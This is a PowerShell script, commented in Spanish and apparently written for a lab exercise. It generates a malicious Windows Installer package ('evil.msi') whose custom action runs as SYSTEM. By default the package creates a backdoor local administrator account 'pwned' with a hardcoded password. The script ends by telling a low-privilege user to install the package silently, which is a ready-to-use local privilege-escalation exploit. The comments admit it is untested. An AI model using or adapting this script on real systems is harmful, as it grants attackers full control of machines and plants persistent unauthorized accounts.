# === GENERAR evil.msi EN LA VICTIMA con PowerShell puro (sin Kali/msfvenom) ===
# Ejecutar en la VM de laboratorio. Usa la API COM WindowsInstaller para crear un .msi
# con una custom action diferida y SIN impersonacion (Type 3106 = EXE + Directory +
# InScript + NoImpersonate) -> el comando se ejecuta como SYSTEM al instalar.
#
# >>> VERIFICAR EN LA VM <<<  No se ha podido probar fuera de Windows. Si algo falla, usa
#     la via clasica con msfvenom (ver exploit.ps1 / README).
param(
    [string]$Cmd = 'net user pwned P@ssw0rd123! /add & net localgroup Administradores pwned /add & net localgroup Administrators pwned /add',
    [string]$Out = (Join-Path $PSScriptRoot 'evil.msi')
)
$ErrorActionPreference = 'Stop'
if (Test-Path $Out) { Remove-Item $Out -Force }

$installer = New-Object -ComObject WindowsInstaller.Installer
# (no llamar \$args a un parametro: es una variable automatica de PowerShell)
function IM($obj,$method,$argv){ $obj.GetType().InvokeMember($method,'InvokeMethod',$null,$obj,$argv) }
function SetP($obj,$name,$argv){ $obj.GetType().InvokeMember($name,'SetProperty',$null,$obj,$argv) | Out-Null }
function GetP($obj,$name,$argv){ $obj.GetType().InvokeMember($name,'GetProperty',$null,$obj,$argv) }

# msiOpenDatabaseModeCreate = 3
$db = IM $installer 'OpenDatabase' @($Out,3)
function Sql($q){ $v=IM $db 'OpenView' @($q); IM $v 'Execute' $null; IM $v 'Close' $null }

# --- Esquema minimo ---
Sql("CREATE TABLE ``Property`` (``Property`` CHAR(72) NOT NULL, ``Value`` CHAR(0) NOT NULL TEMPORARY PRIMARY KEY ``Property``)")
Sql("CREATE TABLE ``Directory`` (``Directory`` CHAR(72) NOT NULL, ``Directory_Parent`` CHAR(72), ``DefaultDir`` CHAR(255) NOT NULL TEMPORARY PRIMARY KEY ``Directory``)")
Sql("CREATE TABLE ``CustomAction`` (``Action`` CHAR(72) NOT NULL, ``Type`` SHORT NOT NULL, ``Source`` CHAR(72), ``Target`` CHAR(255) TEMPORARY PRIMARY KEY ``Action``)")
Sql("CREATE TABLE ``InstallExecuteSequence`` (``Action`` CHAR(72) NOT NULL, ``Condition`` CHAR(255), ``Sequence`` SHORT TEMPORARY PRIMARY KEY ``Action``)")

# --- Propiedades obligatorias ---
$guid = '{' + ([guid]::NewGuid().ToString().ToUpper()) + '}'
Sql("INSERT INTO ``Property`` (``Property``,``Value``) VALUES ('ProductCode','$guid')")
Sql("INSERT INTO ``Property`` (``Property``,``Value``) VALUES ('ProductName','LabPkg')")
Sql("INSERT INTO ``Property`` (``Property``,``Value``) VALUES ('ProductVersion','1.0.0')")
Sql("INSERT INTO ``Property`` (``Property``,``Value``) VALUES ('ProductLanguage','1033')")
Sql("INSERT INTO ``Property`` (``Property``,``Value``) VALUES ('Manufacturer','Lab')")
Sql("INSERT INTO ``Property`` (``Property``,``Value``) VALUES ('ALLUSERS','1')")

# --- Directorio raiz ---
Sql("INSERT INTO ``Directory`` (``Directory``,``Directory_Parent``,``DefaultDir``) VALUES ('TARGETDIR','','SourceDir')")

# --- Custom action: Type 3106 = EXE(2)+Directory(0x20)+InScript(0x400)+NoImpersonate(0x800) ---
#     Source = un Directory; Target = la linea de comandos (corre como SYSTEM, diferida)
# Type 34 exige la ruta completa del ejecutable: [SystemFolder] = C:\Windows\SysWOW64 o System32
$target = '[SystemFolder]cmd.exe /c ' + $Cmd
$target = $target -replace "'","''"
Sql("INSERT INTO ``CustomAction`` (``Action``,``Type``,``Source``,``Target``) VALUES ('RunEvil',3106,'TARGETDIR','$target')")

# --- Secuencia de instalacion (la CA diferida va entre InstallInitialize y InstallFinalize) ---
Sql("INSERT INTO ``InstallExecuteSequence`` (``Action``,``Sequence``) VALUES ('CostInitialize',800)")
Sql("INSERT INTO ``InstallExecuteSequence`` (``Action``,``Sequence``) VALUES ('FileCost',900)")
Sql("INSERT INTO ``InstallExecuteSequence`` (``Action``,``Sequence``) VALUES ('CostFinalize',1000)")
Sql("INSERT INTO ``InstallExecuteSequence`` (``Action``,``Sequence``) VALUES ('InstallValidate',1400)")
Sql("INSERT INTO ``InstallExecuteSequence`` (``Action``,``Sequence``) VALUES ('InstallInitialize',1500)")
Sql("INSERT INTO ``InstallExecuteSequence`` (``Action``,``Sequence``) VALUES ('RunEvil',1600)")
Sql("INSERT INTO ``InstallExecuteSequence`` (``Action``,``Sequence``) VALUES ('InstallFinalize',2600)")

# --- Summary Information: sin ella msiexec rechaza el paquete (error 1620) ---
$si = GetP $db 'SummaryInformation' @(20)
SetP $si 'Property' @(2,'LabPkg')                                   # Title
SetP $si 'Property' @(4,'Lab')                                      # Author
SetP $si 'Property' @(7,'Intel;1033')                               # Template (plataforma;idioma)
SetP $si 'Property' @(9,('{' + [guid]::NewGuid().ToString().ToUpper() + '}'))   # Revision = PackageCode
SetP $si 'Property' @(14,200)                                       # PageCount = version de esquema
SetP $si 'Property' @(15,2)                                         # WordCount: nombres largos, comprimido
IM $si 'Persist' $null

IM $db 'Commit' $null
Write-Host "[+] Generado: $Out" -ForegroundColor Green
Write-Host "[i] Instalalo como lowpriv:  msiexec /quiet /qn /i `"$Out`"   (corre como SYSTEM)" -ForegroundColor Yellow
Write-Host "[!] No probado fuera de Windows: si msiexec da error 1620/validacion, usa la via msfvenom." -ForegroundColor DarkYellow
